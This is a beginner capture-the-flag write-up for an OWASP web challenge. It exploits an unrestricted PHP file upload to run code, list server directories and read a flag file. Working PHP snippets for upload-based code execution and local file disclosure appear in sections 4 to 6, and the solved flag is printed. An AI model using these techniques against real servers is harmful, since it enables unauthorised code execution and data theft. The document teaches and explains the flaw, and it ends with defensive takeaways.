# OWASP Level 0x11 – Secure Storage Drive

**Category:** Web
**Vulnerability:** Unrestricted File Upload – PHP Code Execution and Local File Disclosure
**CWE:** CWE-434 – Unrestricted Upload of File with Dangerous Type
**Difficulty:** Beginner

## 1. Overview

The challenge provided a file upload feature called Secure Storage Drive. The objective was to investigate how uploaded files were handled and determine whether the upload functionality could be abused to access sensitive files on the server.

## 2. Inspecting the Source Code

Before uploading anything, I inspected the source code provided with the challenge.

A few things caught my attention:

- The application extracted the file extension using `pathinfo()`.
- It generated a random filename using MD5, but retained the original file extension.
- Uploaded files were stored inside the `images` directory.
- The only validation I could find was a file-size check that rejected files larger than 1000 bytes.
- There was no proper validation of the uploaded file type or its contents.

The important part was that the application accepted the original file extension and stored the uploaded file in a web-accessible directory.

## 3. Initial File Upload

I first uploaded a simple text file named `test.txt`.

The page displayed:

```text
hello OWASP
```

This confirmed that the upload functionality was working.

## 4. Testing PHP Execution

Next, I wanted to check whether the server executed uploaded PHP files.

I created a file named `test.php`:

```php
<?php
echo "PHP_EXECUTION_TEST";
?>
```

After uploading it and opening the generated URL, the browser displayed:

```text
PHP_EXECUTION_TEST
```

This confirmed that uploaded PHP files were being executed by the server.

## 5. Finding the Flag File

Since PHP execution was possible, I decided to explore the server directories using another PHP file named `inspect.php`.

### Step 1: Finding the Current Directory

Initially, I used PHP's `__DIR__` magic constant to find the directory in which my uploaded script was running.

```php
<?php
echo __DIR__;
?>
```

After uploading and opening the file, it displayed:

```text
/var/www/localhost/htdocs/images
```

Now I knew where my uploaded PHP files were stored.

### Step 2: Exploring Parent Directories

I learned that `dirname()` returns the parent directory of a given path.

For example:

- `__DIR__` refers to the current directory.
- `dirname(__DIR__)` moves one directory level up.
- `dirname(dirname(__DIR__))` moves two directory levels up.

Since the uploaded script was inside `images`, moving one level up would take me to `htdocs`, where other website files might be present.

### Step 3: Searching for the Flag

I modified `inspect.php` to scan the current directory and its parent directories for filenames containing the word `flag`.

```php
<?php
foreach ([__DIR__, dirname(__DIR__), dirname(dirname(__DIR__))] as $dir) {
    foreach (scandir($dir) as $file) {
        if (stripos($file, 'flag') !== false) {
            echo $dir . '/' . $file . "\n";
        }
    }
}
?>
```

Here:

- `scandir($dir)` lists the files and folders inside a directory.
- `stripos($file, 'flag')` searches for the word `flag` in a filename, ignoring uppercase and lowercase differences.
- `echo` prints the full path of matching files.

After uploading and opening the modified `inspect.php`, the output revealed:

```text
/var/www/localhost/htdocs/flag.php
```

This is how I discovered the location of the flag file instead of guessing its path.

## 6. Reading the Flag File

I then created `read.php` to read the discovered file:

```php
<?php
echo file_get_contents('/var/www/localhost/htdocs/flag.php');
?>
```

After uploading it and clicking Submit, the browser displayed a blank page.

However, when I inspected the page source, I found:

```php
<?php
    $flag="oswap{0bb6c320c1231f1fffe7805e393176d4}";
?>
```

The flag was successfully recovered!

## 7. Vulnerability Explanation

The application accepted uploaded files without properly restricting their extensions or validating their contents.

Because uploaded PHP files could execute inside the server's web-accessible `images` directory, it was possible to execute PHP code in the context of the web server.

This allowed directory enumeration and reading a sensitive PHP file outside the upload directory.

The underlying issues were:

- Insufficient file upload validation.
- Execution of uploaded PHP files.
- Exposure of sensitive server-side files.

## 8. Flag

```text
oswap{0bb6c320c1231f1fffe7805e393176d4}
```

## 9. Key Takeaways

- File upload functionality must validate file extensions, MIME types, and actual file contents.
- Uploaded files should be stored outside the web root whenever possible.
- User-uploaded files should never be executable.
- Sensitive server-side files must not be accessible through insecure file operations.
- Upload restrictions should be enforced on the server, not just in the browser.
